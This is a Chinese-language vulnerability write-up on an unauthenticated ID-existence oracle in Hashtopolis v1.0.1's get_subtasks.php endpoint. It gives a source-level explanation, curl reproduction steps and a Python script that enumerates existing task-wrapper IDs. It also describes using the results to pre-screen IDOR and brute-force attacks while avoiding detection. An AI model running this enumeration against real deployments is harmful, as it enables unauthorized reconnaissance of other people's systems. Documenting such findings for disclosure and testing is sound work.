# Hashtopolis v1.0.1 /ajax/get_subtasks.php 未授权存在性 oracle

## 1. 结论

`/ajax/get_subtasks.php` 未做登录守卫，匿名请求即可进入业务代码，形成稳定的
**taskWrapperId 存在性 oracle**：

| 条件 | HTTP | Content-Length | Body |
|---|---|---|---|
| 无 taskWrapperId 参数 | 500 | 0 | 空 |
| taskWrapperId 不存在 | 200 | 21 | `Invalid task wrapper!` |
| taskWrapperId 存在 | 500 | 0 | 空 |

不返回任何任务/子任务数据（真正取数据的分支需要合法 session），因此危害限定为
「未授权枚举数据库主键是否存在」+「未处理致命错误」。

## 2. 原理（源码层）

`src/ajax/get_subtasks.php`（v1.0.1）逻辑等价于：

```php
$twId = $_GET['taskWrapperId'];                    // 未做登录检查、未做类型强校验
$tw   = AbstractModelFactory::getFromDB('TaskWrapper', $twId);  // WHERE pk = ? 参数化
if ($tw === null || $tw === false) {
    echo "Invalid task wrapper!";                 // 不存在 → 200 + 固定文案
    exit;
}
// 存在记录 → 继续走权限判断，但未登录：
AccessUtils::userCanAccessTask($tw, Login::getInstance()->getUser());
//                                  ^^^^^^^^^^^^^^^^^^^^^^^^ 未登录返回 null
// AccessUtils::userCanAccessTask() 内部直接 $user->getId()
// → "Call to a member function getId() on null" 致命错误
// → HTTP 500，错误详情未输出（displayErrorDetails 关时 body 为空）
```

两个关键点：
1. **查库发生在鉴权之前**，所以「有没有这条记录」这一位信息在登录墙之前就泄露了。
2. **null 用户没有做判空**，命中记录后必崩 —— 这既是 bug，也是 oracle 的「真」分支。

`AbstractModelFactory::getFromDB` 使用 `WHERE pk = ?` 参数化，**不存在 SQL 注入**，
不要在此处投入时间。

## 3. 复现

前置：目标可达，无需任何凭据。本机有代理/TUN 时 curl 加 `--noproxy '*'`。

```bash
HOST=hapi.example.com

# (a) 无参数：证明未登录即进入业务代码
curl -sk --noproxy '*' -i "https://$HOST/ajax/get_subtasks.php"

# (b) 不存在的 ID
curl -sk --noproxy '*' -i "https://$HOST/ajax/get_subtasks.php?taskWrapperId=1"

# (c) 存在的 ID
curl -sk --noproxy '*' -i "https://$HOST/ajax/get_subtasks.php?taskWrapperId=100"
```

期望回显：

```
HTTP/1.1 200 OK
Content-Length: 21

Invalid task wrapper!
```

```
HTTP/1.1 500 Internal Server Error
Content-Length: 0
```

## 4. 批量枚举脚本

```python
#!/usr/bin/env python3
# enumerate_tw.py <base_url> <start> <end>
# 例: python enumerate_tw.py https://hapi.example.com 0 300
import sys, time
import requests

base, lo, hi = sys.argv[1].rstrip('/'), int(sys.argv[2]), int(sys.argv[3])
s = requests.Session()
s.trust_env = False              # 绕过系统代理，等价 curl --noproxy '*'
s.headers['User-Agent'] = 'Mozilla/5.0'
exists, unstable = [], []

for i in range(lo, hi + 1):
    codes = []
    for _ in range(3):           # 重试，抵抗 CF/后端偶发 5xx
        try:
            r = s.get(f'{base}/ajax/get_subtasks.php',
                      params={'taskWrapperId': i}, timeout=15, verify=False)
            codes.append((r.status_code, len(r.content)))
        except Exception:
            codes.append((-1, -1))
        time.sleep(0.15)
    # 多数表决
    hit500 = sum(1 for c, l in codes if c == 500 and l == 0)
    hit200 = sum(1 for c, l in codes if c == 200 and l == 21)
    if hit500 >= 2:
        exists.append(i)
        if hit200:
            unstable.append(i)
    elif hit200 < 2:
        unstable.append(i)

print('exists(%d):' % len(exists), exists)
print('unstable:', sorted(set(unstable)))
```

判据：
- `500 + Content-Length: 0` → ID 存在
- `200 + Content-Length: 21 + body "Invalid task wrapper!"` → ID 不存在
- 同一 ID 多次结果不一致 → 单独复核，别直接计入

## 5. 参数变体旁证（可选）

| 输入 | 结果 | 说明 |
|---|---|---|
| 无参数 | 500 空体 | 未登录直接进业务代码 |
| `taskWrapperId=0` / `-1` / `999999` | 200 固定文案 | 正常「不存在」分支 |
| `taskWrapperId[]=1` | 500 | PHP TypeError（数组传入标量位） |
| `taskWrapperId=1abc` | 500 | PostgreSQL 非法整型字面量 |
| `taskWrapperId=1.0` | 500 | 同上 |
| `taskWrapperId=1%20OR%201=1` | 500 | 同上，**不是注入成功** |

这些 500 与「ID 存在」的 500 同码不同因，判断存在性时**只用整型 ID**，
否则会把参数错误误判成存在。

## 6. 危害与后续

- 泄露量：仅「该整型主键是否存在」。实测 `0..300` 区间命中 39 个（集中在 71..126），
  可推断部署时间窗与任务规模。
- 不能读取任务名、hashlist、作业内容 —— 那些分支要求合法 session。
- 后续价值：为 ID 定向类攻击（IDOR / 越权 / 爆破）先筛出真实存在的 ID 集合，
  减少无效请求、降低被风控概率。
- 同族可顺手看：`/api/v2/` 侧的其他未授权信息（如 jwks、错误页绝对路径）属独立 finding，
  见知识库对应条目。

## 7. 失败时的常见原因

| 现象 | 原因 |
|---|---|
| 全 404 | 路径不对 / 反代屏蔽 `/ajax/`，先确认产品与版本 |
| 全部 200 且文案一致 | 该版本已加登录守卫或 catch 了 null，oracle 不成立 |
| 全部 500 | 全站 PHP fatal（DB 不可用等），无判别力 |
| 302 → login | 已有守卫 |
| 5xx 抖动严重 | CF/后端不稳，需加大重试并做多数表决 |